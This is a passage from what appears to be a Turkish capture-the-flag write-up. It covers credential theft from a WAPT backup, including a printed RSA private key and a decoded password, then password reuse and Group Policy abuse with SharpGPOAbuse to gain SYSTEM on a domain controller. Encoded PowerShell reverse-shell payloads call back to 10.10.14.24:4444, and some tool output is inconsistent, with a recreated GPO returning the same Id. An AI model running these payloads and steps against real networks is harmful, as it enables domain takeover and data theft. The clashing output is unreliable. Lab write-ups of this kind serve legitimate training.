**Dosyanın Windows Shell API üzerinden de doğrulanması:**

```powershell
$shell = New-Object -com shell.application
$rb = $shell.Namespace(10)
$rb.items()
```
```text
Application  : System.__ComObject
Parent       : System.__ComObject
Name         : wapt-backup-sunday.7z
Path         : C:\$RECYCLE.BIN\S-1-5-21-2386970044-1145388522-2932701813-1103\$RE2XMEG.7z
GetLink      : 
GetFolder    : 
IsLink       : False
IsFolder     : False
IsFileSystem : True
IsBrowsable  : False
ModifyDate   : 10/24/2024 8:16:29 PM
Size         : 30416987
Type         : 7Z File
```

**Önemli pratik not:** `Shell.Application` COM nesnesinin `Namespace(10)` metodu, Windows'un Recycle Bin özel klasörüne (CSIDL 10) karşılık geliyor; bu yöntem, dosyayı doğrudan silinmeden önceki haliyle (gerçek adıyla) listeleyip doğrulamamızı sağlıyor — manuel `$I` dosyası parse işlemine bir çapraz kontrol.

---

### 4.8 Bulgu #7 — 7z Arşivinin İncelenmesi ve WAPT Konfigürasyonundan Parola Sızıntısı

Dosyayı indirip arşiv içeriğini `conf`/`keys` gibi hassas dizinler için filtreliyoruz:

```bash
7z l wapt-backup-sunday.7z | grep -Ei 'conf/|conf.d/|keys/'
```
```text
2024-10-22 23:12:43 D....            0            0  wapt/templates/wads_template/linux/conf/debian
2024-10-22 23:12:43 D....            0            0  wapt/templates/wads_template/linux/conf/rhel
2024-10-22 23:12:43 D....            0            0  wapt/templates/wads_template/linux/conf/ubuntu
2024-10-22 22:37:01 ....A         1115               wapt/conf/ca-192.168.120.158.crt
2024-10-22 22:37:01 ....A         1679               wapt/conf/ca-192.168.120.158.pem
2024-09-10 19:25:00 ....A          649               wapt/conf/forward_ssl_auth.conf
2024-09-10 19:25:00 ....A          420               wapt/conf/require_ssl_auth.conf
2024-09-10 19:25:00 ....A         1250               wapt/conf/uwsgi_params
2024-10-24 23:14:44 ....A          596               wapt/conf/waptserver.ini
2024-09-10 19:25:00 ....A          187               wapt/conf/waptserver.ini.template
2024-09-10 19:25:00 ....A         2053               wapt/keys/catis.crt
2024-09-10 19:25:00 ....A         1493               wapt/keys/relicencing.crt
2024-09-10 19:25:00 ....A         8236               wapt/keys/tranquilit-codesigning-full-chain.crt
2024-09-10 19:25:00 ....A         2504               wapt/keys/tranquilit-codesigning.crt
2024-09-10 19:25:00 ....A         4378               wapt/templates/wads_template/linux/conf/debian/config_debian_basic.conf
2024-09-10 19:25:00 ....A         6197               wapt/templates/wads_template/linux/conf/debian/debian_desktop_djoin.conf
2024-09-10 19:25:00 ....A         8360               wapt/templates/wads_template/linux/conf/rhel/config_almalinux9.conf
2024-09-10 19:25:00 ....A         2836               wapt/templates/wads_template/linux/conf/ubuntu/config_ubuntu_22.04.01_desktop.conf
2024-09-10 19:25:00 ....A         3846               wapt/templates/wads_template/linux/conf/ubuntu/config_ubuntu_22.04.1.conf
2024-09-10 19:25:00 ....A         7108               wapt/templates/wads_template/windows/conf/win10_with_join_ad_offline.xml
2024-09-10 19:25:00 ....A         7200               wapt/templates/wads_template/windows/conf/win10_with_join_ad_online.xml
2024-09-10 19:25:00 ....A         7247               wapt/templates/wads_template/windows/conf/win11_with_join_ad_offline.xml
2024-09-10 19:25:00 ....A         7340               wapt/templates/wads_template/windows/conf/win11_with_join_ad_online.xml
2024-09-10 19:25:00 ....A         7038               wapt/templates/wads_template/windows/conf/win7_with_join_ad_online.xml
```

**Yorum:** `wapt/conf/waptserver.ini` en kritik dosya — WAPT (Windows Application Packaging Tool), kurumsal yazılım dağıtım/yönetim sistemidir ve server config dosyası genellikle kimlik bilgileri barındırır.

**Dosyanın çıkarılması:**

```bash
7z e wapt-backup-sunday.7z wapt/conf/waptserver.ini -owapt_extract
```
```text
7-Zip 26.02 (x64) : Copyright (c) 1999-2026 Igor Pavlov : 2026-06-25
 64-bit locale=en_US.UTF-8 Threads:4 OPEN_MAX:4096, ASM

Scanning the drive for archives:
1 file, 30416987 bytes (30 MiB)

Extracting archive: wapt-backup-sunday.7z
--
Path = wapt-backup-sunday.7z
Type = 7z
Physical Size = 30416987
Headers Size = 65880
Method = ARM64 LZMA2:26 LZMA:20 BCJ2
Solid = +
Blocks = 3

Everything is Ok

Files: 9
Size:       426651
Compressed: 30416987
```

```bash
cat wapt_extract/waptserver.ini
```
```text
[options]
allow_unauthenticated_registration = True
wads_enable = True
login_on_wads = True
waptwua_enable = True
secret_key = ylPYfn9tTU9IDu9yssP2luKhjQijHKvtuxIzX9aWhPyYKtRO7tMSq5sEurdTwADJ
server_uuid = 646d0847-f8b8-41c3-95bc-51873ec9ae38
token_secret_key = 5jEKVoXmYLSpi5F7plGPB4zII5fpx0cYhGKX5QC0f7dkYpYmkeTXiFlhEJtZwuwD
wapt_password = IXN1QmNpZ0BNZWhUZWQhUgo=
clients_signing_key = C:\wapt\conf\ca-192.168.120.158.pem
clients_signing_certificate = C:\wapt\conf\ca-192.168.120.158.crt

[tftpserver]
root_dir = c:\wapt\waptserver\repository\wads\pxe
log_path = c:\wapt\log
```

**Etki:** `wapt_password = IXN1QmNpZ0BNZWhUZWQhUgo=` satırı açıkça base64 formatında bir değer — WAPT config dosyalarında parolalar genelde bu şekilde "gizlenir" (şifreleme değil, yalnızca encoding).

**İlgili CA özel anahtarının da çıkarılması (tam resim için):**

```bash
7z e wapt-backup-sunday.7z wapt/conf/ca-192.168.120.158.pem -owapt_extract
```
```text
7-Zip 26.02 (x64) : Copyright (c) 1999-2026 Igor Pavlov : 2026-06-25
 64-bit locale=en_US.UTF-8 Threads:4 OPEN_MAX:4096, ASM

Scanning the drive for archives:
1 file, 30416987 bytes (30 MiB)

Extracting archive: wapt-backup-sunday.7z
--
Path = wapt-backup-sunday.7z
Type = 7z
Physical Size = 30416987
Headers Size = 65880
Method = ARM64 LZMA2:26 LZMA:20 BCJ2
Solid = +
Blocks = 3

Everything is Ok

Files: 5
Size:       423736
Compressed: 30416987
```

```bash
cat wapt_extract/ca-192.168.120.158.pem
```
```text
-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAtrbsr3feDrFyBvHtqaqlqGlCE0yqF8A3OBZA1BkcKBzr+wvd
kQoOX55hlKEMbNGAASD5gPD9rTTIofLFD7GFhkS+2P7DbP5VVZFx65WFEsY+Wb9b
byPVcuKZC38VCjhABsZSAOwIna3lLwZDPnDF83Wuna5ut30R8Jo0dCLLQ6SM/tS+
gwQKrWqLozl1OTQzb+SsceUPRaRF+vJkc+LMWRJ9DA4JbPBVBwZmPsS9c23lI/bS
R70JPkCmK8qW7eswARqzYRy48ADPNyvF962gMmCLbBG/OppbeaNmvvEj1dnPkgP8
y3uZcK4pHXgtS5YYsYHlrEogyP7oaupISAFyZQIDAQABAoIBACUMmJfH/Y4LKyz/
V4rE4Ixys4RIUmE4h7nmwUSAxvXXT357XHUxjdKTwgOqWGOkY4lXD2C2/Slm/5vf
J1hUTdf5Dp3fou7x74nHUUtM6UvySOhX5gl2QaznB9ON9E07NLhq9GvdcK3Qeh17
7py1r137qemtWiP4x297RVGbUI4pcoys4C6haElAxafrR9cbXeR2+PZqWU7BlmBq
Rc21bgf7sbeAbXoSVlK/+Zm51sHP8iGgXbSrM/aNVb0jkcEVVs24J7svUnF/rPvq
z9+VzKJisjhPQBGAodKGz1W/dfYHv1lzgrVjil7AQkrf4J8DKfrgzWgDiGIskNN2
McYNX0ECgYEA7uZIcl8pBOHOF+57gkbW7UP4pAHDnr59fFg4EVghzJlqtT5EfQUW
WHkLAla0dAxGOLdUPK+NRLaG80cxrM0RyDgP/B0s5sNUgKavMVyZAEfwZBo7H+cA
n6CIXYHXrwvwwlDiO5Gojp3PsWnKQ/FmblQpw0vwWvC9N0tiJG5AIhUCgYEAw8sU
PyCH4W5uBwFCkUBSba91panqsksbg/79eZQ+/a3wEKMxEuq8LW0D9L1J+SfW+j13
lKFvYnsaCGCwvwqUBLp6oaATY7y1Rk7Ws6bbcdoTmPBfWfE0nEpdti47RS2C2UHF
MByYlJ0mEjxL9qp2sTPai+Od+qwklXqN1nFhMxECgYAqStY0eSg31wm3Lt7ql0Ph
SRExZ6aL6ckpRCzY1TNWlypO37EcONRV4UfTqCnWCX48+CePfryRl4aYdtgScVNe
kJ4z0a5rQ9Un2VpWcMAdTp79+a7R3QE9QRwjAaN/N6vtmogSZ5zhcoqcK9BE6u1p
RrkF++GXF9tHeK7tKB9uaQKBgQCyDamA6wWHJdTbe/LcguEzLIBRwp9Tuufv9uDu
QrmyGw8ZIj9Lk7rDmMMjO0zdT7S551IrEVBo/8gh3ER/x4/qaOeCuj9H0WIM6T9p
KxGfjRGLYPVlpuwQQbTNK2ftNkErcBtx8F91rx/jL4BpdoXwClbyJnIRd6Dhaw03
+e3J8QKBgQDJyl2HqkF+nmz14xTXKWsMRoSuAYdSk3K+KcH1AKMe+NHgrlBHGeIZ
5nD/I0RyJTOHWJjRUP4cUhM+HRf3RJDmOnR0lyOIdZ8tSFw06kma0eIYrpO0Q7cJ
xXbJzR4RErWo1giVY/GcsdCKUiDKy5FAXsncb3wAaU29PcLCUrP5kA==
-----END RSA PRIVATE KEY-----
```

**Yorum:** Bu özel anahtar bu senaryoda doğrudan kullanılmadı, ama bir WAPT istemcisi/sunucusu ile sahte paket imzalama gibi ileri seviye senaryolarda değerli olabilirdi. Asıl kritik veri `wapt_password` idi.

**Base64 decode:**

```bash
echo IXN1QmNpZ0BNZWhUZWQhUgo= | base64 -d
```
```text
!suBcig@MehTed!R
```

**Etki:** `wapt_password` çözüldüğünde ortaya çıkan **`!suBcig@MehTed!R`** parolası, sistemdeki kullanıcı listesiyle eşleştirilecek — bu klasik bir "config dosyasındaki parola, aslında bir AD kullanıcısının da parolasıdır" (parola tekrar kullanımı) senaryosu.

---

### 4.9 Bulgu #8 — m.schoolbus Hesabının Ele Geçirilmesi

Sistemdeki kullanıcı listesine bakıyoruz:

```powershell
cd C:\Users
ls
```
```text
    Directory: C:\Users

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d----           3/11/2025  3:37 PM                Administrator
d----          12/12/2026  1:13 PM                f.frizzle
d----          10/29/2024  7:31 AM                M.SchoolBus
d-r--          10/29/2024  7:13 AM                Public
d----           2/19/2025  1:35 PM                v.frizzle
d----           2/19/2025  1:35 PM                w.Webservice
```

Çözülen parolayı `m.schoolbus` ile deniyoruz:

```bash
netexec smb frizzdc.frizz.htb -u m.schoolbus -p '!suBcig@MehTed!R' -k
```
```text
SMB         frizzdc.frizz.htb 445    frizzdc          [*]  x64 (name:frizzdc) (domain:frizz.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         frizzdc.frizz.htb 445    frizzdc          [+] frizz.htb\m.schoolbus:!suBcig@MehTed!R 
```

```bash
netexec ssh frizzdc.frizz.htb -u m.schoolbus -p '!suBcig@MehTed!R' -k
```
```text
SSH         frizzdc.frizz.htb 22     frizzdc.frizz.htb [*] SSH-2.0-OpenSSH_for_Windows_9.5
```

**Etki:** Parola doğrulandı — klasik credential reuse. TGT alıp devam ediyoruz:

```bash
kinit m.schoolbus@FRIZZ.HTB
```
```text
Password for m.schoolbus@FRIZZ.HTB: 
```

```bash
klist
```
```text
Ticket cache: FILE:/tmp/krb5cc_0
Default principal: m.schoolbus@FRIZZ.HTB

Valid starting       Expires              Service principal
12/12/2026 16:20:22  12/13/2026 02:20:22  krbtgt/FRIZZ.HTB@FRIZZ.HTB
        renew until 12/13/2026 16:20:17
```

---

### 4.10 Bulgu #9 — m.schoolbus'ın Grup Üyeliklerinin ve GPO Yetkisinin Analizi

```powershell
whoami /groups
```
```text
GROUP INFORMATION
-----------------

Group Name                                   Type             SID                                            Attributes                                                    
============================================ ================ ============================================== ===============================================================
Everyone                                     Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group            
BUILTIN\Remote Management Users              Alias            S-1-5-32-580                                   Mandatory group, Enabled by default, Enabled group            
BUILTIN\Users                                Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group            
BUILTIN\Pre-Windows 2000 Compatible Access   Alias            S-1-5-32-554                                   Mandatory group, Enabled by default, Enabled group            
NT AUTHORITY\NETWORK                         Well-known group S-1-5-2                                        Mandatory group, Enabled by default, Enabled group            
NT AUTHORITY\Authenticated Users             Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group            
NT AUTHORITY\This Organization               Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group            
frizz\Desktop Admins                         Group            S-1-5-21-2386970044-1145388522-2932701813-1121 Mandatory group, Enabled by default, Enabled group            
frizz\Group Policy Creator Owners            Group            S-1-5-21-2386970044-1145388522-2932701813-520  Mandatory group, Enabled by default, Enabled group            
Authentication authority asserted identity   Well-known group S-1-18-1                                       Mandatory group, Enabled by default, Enabled group            
frizz\Denied RODC Password Replication Group Alias            S-1-5-21-2386970044-1145388522-2932701813-572  Mandatory group, Enabled by default, Enabled group, Local Group
Mandatory Label\Medium Mandatory Level       Label            S-1-16-8192 
```

**Kritik bulgu:** `m.schoolbus`, **`frizz\Group Policy Creator Owners`** grubunun üyesi. Bu grubun üyeleri, domainde **yeni GPO'lar oluşturabilir** — ve eğer kendi oluşturdukları GPO'yu bir OU'ya veya domain köküne bağlama (link) yetkileri de varsa, bu GPO'nun uygulandığı her bilgisayarda (Domain Controller dahil) kod çalıştırabilir hale gelirler. Bu, AD'de bilinen klasik bir **GPO Abuse** yetki yükseltme vektörü.

**Domain bilgilerinin doğrulanması:**

```powershell
Get-ADDomain
```
```text
AllowedDNSSuffixes                 : {}
ChildDomains                       : {}
ComputersContainer                 : CN=Computers,DC=frizz,DC=htb
DeletedObjectsContainer            : CN=Deleted Objects,DC=frizz,DC=htb
DistinguishedName                  : DC=frizz,DC=htb
DNSRoot                            : frizz.htb
DomainControllersContainer         : OU=Domain Controllers,DC=frizz,DC=htb
DomainMode                         : Windows2016Domain
DomainSID                          : S-1-5-21-2386970044-1145388522-2932701813
ForeignSecurityPrincipalsContainer : CN=ForeignSecurityPrincipals,DC=frizz,DC=htb
Forest                             : frizz.htb
InfrastructureMaster               : frizzdc.frizz.htb
LastLogonReplicationInterval       : 
LinkedGroupPolicyObjects           : {CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System,DC=frizz,DC=htb}
LostAndFoundContainer              : CN=LostAndFound,DC=frizz,DC=htb
ManagedBy                          : 
Name                               : frizz
NetBIOSName                        : frizz
ObjectClass                        : domainDNS
ObjectGUID                         : ca7f1f51-b9c8-45e7-ab05-c1cf715db0ee
ParentDomain                       : 
PDCEmulator                        : frizzdc.frizz.htb
PublicKeyRequiredPasswordRolling   : True
QuotasContainer                    : CN=NTDS Quotas,DC=frizz,DC=htb
ReadOnlyReplicaDirectoryServers    : {}
ReplicaDirectoryServers            : {frizzdc.frizz.htb}
RIDMaster                          : frizzdc.frizz.htb
SubordinateReferences              : {DC=ForestDnsZones,DC=frizz,DC=htb, DC=DomainDnsZones,DC=frizz,DC=htb, CN=Configuration,DC=frizz,DC=htb}
SystemsContainer                   : CN=System,DC=frizz,DC=htb
UsersContainer                     : CN=Users,DC=frizz,DC=htb
```

**Mevcut GPO'ların ve sahiplerinin listelenmesi:**

```powershell
Get-GPO -All | Select-Object DisplayName,Owner,Id
```
```text
DisplayName                       Owner               Id
-----------                       -----               --
Default Domain Policy             frizz\Domain Admins 31b2f340-016d-11d2-945f-00c04fb984f9
Default Domain Controllers Policy frizz\Domain Admins 6ac1786c-016f-11d2-945f-00c04fb984f9
```

**Grup üyeliğinin netleştirilmesi:**

```powershell
Get-ADGroupMember "Desktop Admins"
```
```text
distinguishedName : CN=M.SchoolBus,OU=Class_Frizz,DC=frizz,DC=htb
name              : M.SchoolBus
objectClass       : user
objectGUID        : b1dbb2ff-284f-4706-bdfe-0778f72647f7
SamAccountName    : M.SchoolBus
SID               : S-1-5-21-2386970044-1145388522-2932701813-1106
```

**Mevcut GPO'lardaki izin yapısının incelenmesi:**

```powershell
Get-GPO -All | ForEach-Object {
    Get-GPPermission -Guid $_.Id -All |
    Select-Object @{N='GPO';E={$_.TargetName}},Permission
}
```
```text
GPO Permission
--- ----------
    GpoCustom
    GpoCustom
    GpoEditDeleteModifySecurity
    GpoApply
    GpoRead
    GpoCustom
    GpoCustom
    GpoEditDeleteModifySecurity
    GpoApply
    GpoRead
```

**Araç durumu:** Makinede zaten hazır bulunan `SharpGPOAbuse.exe`'yi kontrol ediyoruz — bu tool, ortamın tasarımının bize GPO abuse yapmamızı beklediğinin bir göstergesi:

```powershell
Get-Item C:\Windows\Temp\SharpGPOAbuse.exe
```
```text
    Directory: C:\Windows\Temp

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a---          12/12/2026  1:26 PM          71168
```

---

### 4.11 Bulgu #10 — GPO Abuse: Yeni GPO Oluşturma, Bağlama ve SharpGPOAbuse ile Görev Enjeksiyonu

**İlk kanıt amaçlı deneme — basit bir komutla GPO abuse'un çalıştığının doğrulanması:**

```powershell
New-GPO -name "burak"
```
```text
DisplayName      : burak
DomainName       : frizz.htb
Owner            : frizz\M.SchoolBus
Id               : 1c29d6a2-7115-4996-8b06-9f0ca0d9105a
GpoStatus        : AllSettingsEnabled
Description      : 
CreationTime     : 12/12/2026 1:27:48 PM
ModificationTime : 12/12/2026 1:27:48 PM
UserVersion      : 
ComputerVersion  : 
WmiFilter        : 
```

```powershell
New-GPLink -Name "burak" -target "DC=frizz,DC=htb"
```
```text
GpoId       : 1c29d6a2-7115-4996-8b06-9f0ca0d9105a
DisplayName : burak
Enabled     : True
Enforced    : False
Target      : DC=frizz,DC=htb
Order       : 2
```

**Etki doğrulandı:** `m.schoolbus`, kendi oluşturduğu GPO'yu doğrudan domain köküne (`DC=frizz,DC=htb`) bağlayabiliyor — bu, domain'deki **her bilgisayara** (Domain Controller dahil) bu GPO'nun uygulanacağı anlamına geliyor.

**SharpGPOAbuse ile zamanlanmış görev enjeksiyonu (önce basit bir doğrulama komutuyla):**

```powershell
\windows\temp\SharpGPOAbuse.exe --addcomputertask --GPOName "burak" --Author "burak" --TaskName "RevShell" --Command "powershell.exe" --Arguments "whoami > \users\m.schoolbus\test"
```
```text
[+] Domain = frizz.htb
[+] Domain Controller = frizzdc.frizz.htb
[+] Distinguished Name = CN=Policies,CN=System,DC=frizz,DC=htb
[+] GUID of "burak" is: {1C29D6A2-7115-4996-8B06-9F0CA0D9105A}
[+] Creating file \\frizz.htb\SysVol\frizz.htb\Policies\{1C29D6A2-7115-4996-8B06-9F0CA0D9105A}\Machine\Preferences\ScheduledTasks\ScheduledTasks.xml
[+] versionNumber attribute changed successfully
[+] The version number in GPT.ini was increased successfully.
[+] The GPO was modified to include a new immediate task. Wait for the GPO refresh cycle.
[+] Done!
```

```powershell
Test-Path C:\Users\M.SchoolBus\test
```
```text
False
```

**GPO'nun uygulanmasını zorlamak için `gpupdate`:**

```powershell
gpupdate /force
```
```text
Updating policy...

Computer Policy update has completed successfully.
User Policy update has completed successfully.
```

```powershell
cat \users\m.schoolbus\test
```
```text
nt authority\system
```

**Etki doğrulandı:** GPO üzerinden enjekte edilen **Scheduled Task**, Domain Controller üzerinde **`nt authority\system`** bağlamında çalıştı! GPO, bilgisayar hesabına (Computer Configuration) uygulandığı için, görev de DC'nin yerel SYSTEM bağlamında tetikleniyor. Artık doğrudan bir reverse shell komutu enjekte edebiliriz.

**İkinci bir GPO ile reverse shell denemesi (ilk encoding denemesi — çift encode sorunu nedeniyle başarısız oldu):**

```powershell
New-GPO -name "burak-rev"
```
```text
DisplayName      : burak-rev
DomainName       : frizz.htb
Owner            : frizz\M.SchoolBus
Id               : e5340c6a-5072-46ca-bd5e-309e179392a5
GpoStatus        : AllSettingsEnabled
Description      : 
CreationTime     : 12/12/2026 1:30:15 PM
ModificationTime : 12/12/2026 1:30:15 PM
UserVersion      : 
ComputerVersion  : 
WmiFilter        : 
```

```powershell
New-GPLink -Name "burak-rev" -target "DC=frizz,DC=htb"
```
```text
GpoId       : e5340c6a-5072-46ca-bd5e-309e179392a5
DisplayName : burak-rev
Enabled     : True
Enforced    : False
Target      : DC=frizz,DC=htb
Order       : 2
```

```powershell
\windows\temp\SharpGPOAbuse.exe --addcomputertask --GPOName "burak-rev" --Author "burak" --TaskName "RevShell" --Command "powershell.exe" --Arguments "powershell -e cG93ZXJzaGVsbCAtZSBKQUJqQUd3QWFRQmxBRzRBZEFBZ0FEMEFJQUJPQUdVQWR3QXRBRThBWWdCcUFHVUFZd0IwQUNBQVV3QjVBSE1BZEFCbEFHMEFMZ0JPQUdVQWRBQXVBRk1BYndCakFHc0FaUUIwQUhNQUxnQlVBRU1BVUFCREFHd0FhUUJsQUc0QWRBQW9BQ0lBTVFBd0FDNEFNUUF3QUM0QU1RQTBBQzRBTWdBMEFDSUFMQUEwQURRQU5BQTBBQ2tBT3dBa0FITUFkQUJ5QUdVQVlRQnRBQ0FBUFFBZ0FDUUFZd0JzQUdrQVpRQnVAHQALgBIAEcAVQBkAHQAQgBUAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AAoAIAAgACAAIAB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsACgAgACAAIAAgACAAIAAgACAAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsACgAgACAAIAAgACAAIAAgACAAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAKACAAIAAgACAAIAAgACAAIAAkAHMAZQBuAGQAYgBhAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAnAFAAUwAgACcAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAnAD4AIAAnADsACgAgACAAIAAgACAAIAAgACAAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAKACAAIAAgACAAIAAgACAAIAAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsACgAgACAAIAAgACAAIAAgACAAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAOwAKACAAIAAgACAAfQAKACAAIAAgACAAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkACgAgACAAIAAgAA=="
[+] Domain = frizz.htb
[+] Domain Controller = frizzdc.frizz.htb
[+] Distinguished Name = CN=Policies,CN=System,DC=frizz,DC=htb
[+] GUID of "burak-rev" is: {E5340C6A-5072-46CA-BD5E-309E179392A5}
[!] The GPO already includes a ScheduledTasks.xml. Use --Force to append to ScheduledTasks.xml or choose another GPO.
[-] Exiting...
```

**Yorum:** SharpGPOAbuse, aynı GPO'ya ikinci kez görev eklememizi reddetti çünkü `ScheduledTasks.xml` zaten vardı (önceki "whoami" testinden kalma). `--Force` kullanmak yerine, iz karmaşasını önlemek için önce eski görevi temizlemeyi deniyoruz:

```powershell
gpupdate /force
```
```text
Updating policy...

Computer Policy update has completed successfully.
User Policy update has completed successfully.
```

```powershell
\windows\temp\SharpGPOAbuse.exe --removecomputertask --GPOName "burak-rev" --TaskName "RevShell"
```
```text
[!] Unknown argument error.
[!] Exiting...
```

**Yorum:** Bu SharpGPOAbuse derlemesinde `--removecomputertask` argümanı desteklenmiyor. Ayrıca encoded payload'ın kendisinde de bir kopyalama/encoding hatası olduğu görüldü (çift encode). Temiz bir sayfa açmak için yeni bir GPO oluşturuyoruz:

```powershell
New-GPO -Name "BurakRev"
```
```text
DisplayName      : BurakRev
DomainName       : frizz.htb
Owner            : frizz\M.SchoolBus
Id               : 1de88604-eba9-45a3-9475-f42478fdc7a9
GpoStatus        : AllSettingsEnabled
Description      : 
CreationTime     : 12/12/2026 1:40:14 PM
ModificationTime : 12/12/2026 1:40:14 PM
UserVersion      : 
ComputerVersion  : 
WmiFilter        : 
```

```powershell
New-GPLink -Name "BurakRev" -Target "DC=frizz,DC=htb"
```
```text
GpoId       : 1de88604-eba9-45a3-9475-f42478fdc7a9
DisplayName : BurakRev
Enabled     : True
Enforced    : False
Target      : DC=frizz,DC=htb
Order       : 2
```

**Bu sefer payload'ı bir dosyaya yazıp `cmd.exe /c` ile dolaylı çağırmayı deniyoruz:**

```powershell
$b64 = "JABUAEMAUABDAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBTAG8AYwBrAGUAdABzAC4AVABDAFAAQwBsAGkAZQBuAHQAKAAnADEAMAAuADEAMAAuADEANAAuADIANAAnACwANAA0ADQANAApADsAJABOAGUAdAB3AG8AcgBrAFMAdAByAGUAYQBtACAAPQAgACQAVABDAFAAQwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwAkAFMAdAByAGUAYQBtAFcAcgBpAHQAZQByACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAoACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQApADsAZgB1AG4AYwB0AGkAbwBuACAAVwByAGkAdABlAFQAbwBTAHQAcgBlAGEAbQAgACgAJABTAHQAcgBpAG4AZwApACAAewBbAGIAeQB0AGUAWwBdAF0AJABzAGMAcgBpAHAAdAA6AEIAdQBmAGYAZQByACAAPQAgADAALgAuACQAVABDAFAAQwBsAGkAZQBuAHQALgBSAGUAYwBlAGkAdgBlAEIAdQBmAGYAZQByAFMAaQB6AGUAIAB8ACAAJQAgAHsAMAB9ADsAJABTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAuAFcAcgBpAHQAZQAoACQAUwB0AHIAaQBuAGcAIAArACAAJwBTAEgARQBMAEwAPgAgACcAKQA7ACQAUwB0AHIAZQBhAG0AVwByAGkAdABlAHIALgBGAGwAdQBzAGgAKAApAH0AOwBXAHIAaQB0AGUAVABvAFMAdAByAGUAYQBtACAAJwAnADsAdwBoAGkAbABlACgAKAAkAEIAeQB0AGUAcwBSAGUAYQBkACAAPQAgACQATgBlAHQAdwBvAHIAawBTAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAEIAdQBmAGYAZQByACwAIAAwACwAIAAkAEIAdQBmAGYAZQByAC4ATABlAG4AZwB0AGgAKQApACAALQBnAHQAIAAwACkAewAkAEMAbwBtAG0AYQBuAGQAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAVQBUAEYAOAApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAEIAdQBmAGYAZQByACwAMAAsACQAQgB5AHQAZQBzAFIAZQBhAGQALQAxACkAOwAkAE8AdQB0AHAAdQB0ACAAPQAgAHQAcgB5AHsASQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuACAAJABDAG8AbQBtAGEAbgBkACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnAH0AYwBhAHQAYwBoAHsAJABfACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAfQA7AFcAcgBpAHQAZQBUAG8AUwB0AHIAZQBhAG0AIAAoACQATwB1AHQAcAB1AHQAKQB9ADsAJABTAHQAcgBlAGEAbQBXAHIAaQB0AGUAcgAuAEMAbABvAHMAZQAoACkA"
```

```powershell
Set-Content -Path C:\Windows\Temp\rev.ps1 -Value "powershell -nop -w hidden -enc $b64"
```

```powershell
\windows\temp\SharpGPOAbuse.exe --addcomputertask --GPOName "BurakRev" --Author "burak" --TaskName "RevShell" --Command "cmd.exe" --Arguments "/c powershell -ExecutionPolicy Bypass -File C:\Windows\Temp\rev.ps1"
```
```text
[+] Domain = frizz.htb
[+] Domain Controller = frizzdc.frizz.htb
[+] Distinguished Name = CN=Policies,CN=System,DC=frizz,DC=htb
[!] Could not retrieve the GPO GUID. The GPO Name was invalid. 
[-] Exiting...
```

**Yorum:** `GPOName` değeri `"BurakRev"` tırnak içinde doğru yazılmış görünse de, SharpGPOAbuse'un GUID çözümlemesi bu isimle eşleşmedi — muhtemelen GPO'nun oluşturulma/replikasyon gecikmesi (AD'nin GPO'yu henüz tam olarak indekslememesi) nedeniyle. Yeni bir GPO ile tekrar deniyoruz, bu sefer `New-GPO` ve `SharpGPOAbuse` arasına yeterli süre bırakarak:

```powershell
New-GPO -Name "BurakRev"
```
```text
DisplayName      : BurakRev
DomainName       : frizz.htb
Owner            : frizz\M.SchoolBus
Id               : 1de88604-eba9-45a3-9475-f42478fdc7a9
GpoStatus        : AllSettingsEnabled
Description      : 
CreationTime     : 12/12/2026 1:40:14 PM
ModificationTime : 12/12/2026 1:40:14 PM
UserVersion      : 
ComputerVersion  : 
WmiFilter        : 
```

```powershell
